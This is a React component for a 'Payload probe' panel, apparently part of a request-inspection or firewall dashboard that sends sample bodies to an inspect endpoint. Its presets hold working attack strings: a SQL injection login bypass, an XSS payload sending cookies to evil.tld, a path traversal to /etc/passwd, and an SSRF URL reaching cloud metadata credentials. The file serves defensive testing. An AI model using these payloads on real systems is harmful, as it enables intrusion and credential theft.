"use client";

import { useState } from "react";

const PRESETS: Record<string, { path: string; body: unknown }> = {
  Benign: { path: "/api/contact", body: { name: "Ada Lovelace", message: "Hi, can you send me pricing details?" } },
  SQLi: { path: "/api/login", body: { user: "admin' OR '1'='1' --", pass: "x" } },
  XSS: { path: "/api/comment", body: { text: '<img src=x onerror="fetch(\'//evil.tld?c=\'+document.cookie)">' } },
  Traversal: { path: "/api/files", body: { file: "../../../../etc/passwd" } },
  SSRF: { path: "/api/fetch", body: { url: "http://169.254.169.254/latest/meta-data/iam/" } },
};

interface Result { verdict?: string; score?: number; findings?: { ruleId: string; description: string; location: string }[]; error?: string }

export default function Probe() {
  const [preset, setPreset] = useState("SQLi");
  const [text, setText] = useState(JSON.stringify(PRESETS.SQLi.body, null, 2));
  const [busy, setBusy] = useState(false);
  const [result, setResult] = useState<Result | null>(null);

  const pick = (k: string) => { setPreset(k); setText(JSON.stringify(PRESETS[k].body, null, 2)); setResult(null); };

  const send = async () => {
    setBusy(true);
    try {
      let body: unknown = text;
      try { body = JSON.parse(text); } catch { /* send as raw string */ }
      const r = await fetch("/api/inspect", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ method: "POST", path: PRESETS[preset]?.path ?? "/probe", body }) });
      setResult(await r.json());
    } catch (e) {
      setResult({ error: e instanceof Error ? e.message : String(e) });
    } finally {
      setBusy(false);
    }
  };

  const tone = result?.verdict === "block" ? "text-danger" : result?.verdict === "flag" ? "text-warn" : "text-safe";

  return (
    <section className="rounded-xl border border-edge bg-panel p-5">
      <h2 className="text-sm font-semibold uppercase tracking-wider text-dim">Payload probe</h2>
      <div className="mt-3 flex flex-wrap gap-1.5">
        {Object.keys(PRESETS).map((k) => (
          <button key={k} onClick={() => pick(k)} className={`rounded-md border px-2 py-1 text-xs ${k === preset ? "border-signal text-signal" : "border-edge text-dim hover:text-ink"}`}>{k}</button>
        ))}
      </div>
      <label htmlFor="probe-body" className="sr-only">Payload JSON</label>
      <textarea id="probe-body" value={text} onChange={(e) => setText(e.target.value)} rows={5} spellCheck={false} className="mt-3 w-full resize-y rounded-lg border border-edge bg-night p-3 font-mono text-xs text-ink outline-none focus:border-signal" />
      <button onClick={send} disabled={busy} className="mt-2 w-full rounded-lg bg-signal py-2 text-sm font-semibold text-night transition hover:brightness-110 disabled:opacity-60">{busy ? "Inspecting…" : "Inspect payload"}</button>
      {result && (
        <div className="mt-3 rounded-lg border border-edge bg-night p-3 text-sm">
          {result.error ? <div className="text-danger">{result.error}</div> : <>
            <div className={`font-mono font-bold ${tone}`}>{result.verdict?.toUpperCase()} · score {result.score}</div>
            <ul className="mt-1 space-y-0.5 text-xs text-dim">{result.findings?.slice(0, 5).map((f) => <li key={f.ruleId + f.location}><span className="font-mono text-ink">{f.ruleId}</span> {f.description} <span className="font-mono">@ {f.location}</span></li>)}</ul>
          </>}
        </div>
      )}
    </section>
  );
}
